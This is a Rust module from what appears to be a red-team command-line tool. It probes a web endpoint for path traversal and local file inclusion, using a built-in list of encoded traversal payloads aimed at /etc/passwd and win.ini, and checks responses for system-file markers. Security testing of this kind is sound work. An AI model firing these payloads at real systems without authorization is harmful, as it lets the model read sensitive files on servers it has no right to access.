//! `krafter red-team traverse` — path traversal / LFI: does a request read a file
//! the route never meant to serve? Proof is file content, not status.

mod args;
mod prove;

#[cfg(test)]
mod tests;

pub use args::Args;

use crate::{cmd, config::Ctx, http};
use serde_json::json;

const DEFAULT_PAYLOADS: &[&str] = &[
    "../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//....//....//etc/passwd",
    "..%252f..%252f..%252f..%252fetc%252fpasswd",
    "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
];
/// Content no ordinary response carries.
const MARKERS: &[&str] = &["root:x:0:0", "[extensions]", "daemon:x:", "bin/bash"];
const BASELINE_VALUE: &str = "rtk-baseline-file";
const SNIPPET: usize = 400;

pub async fn run(args: Args, ctx: &Ctx) -> anyhow::Result<()> {
    let client = http::build_client(&ctx.http)?;
    let payloads =
        crate::cmd::payloads::load(&args.payloads, args.wordlist.as_deref(), DEFAULT_PAYLOADS)?;
    let spec = cmd::base_spec(ctx, "GET", &args.url, &args.headers, None)?;
    let baseline = http::send_once(&client, &spec.render("FUZZ", BASELINE_VALUE), SNIPPET).await;
    eprintln!(
        "krafter: traverse: {} payload(s) into {} (baseline {} bytes)",
        payloads.len(),
        spec.url,
        baseline.body_len
    );
    let mut findings = Vec::new();
    for payload in &payloads {
        let outcome = http::send_once(&client, &spec.render("FUZZ", payload), SNIPPET).await;
        if let Some(marker) = prove::proves(&outcome, &baseline, args.match_substr.as_deref()) {
            findings.push(json!({
                "payload": payload, "status": outcome.status, "marker": marker,
                "body_len": outcome.body_len,
            }));
        }
    }
    let verdict = if findings.is_empty() {
        "NO TRAVERSAL"
    } else {
        "PATH TRAVERSAL"
    };
    cmd::emit(&json!({
        "tool": "traverse", "url_template": spec.url, "verdict": verdict,
        "tested": payloads.len(),
        "baseline": {"status": baseline.status, "body_len": baseline.body_len},
        "findings": findings,
    }));
    Ok(())
}
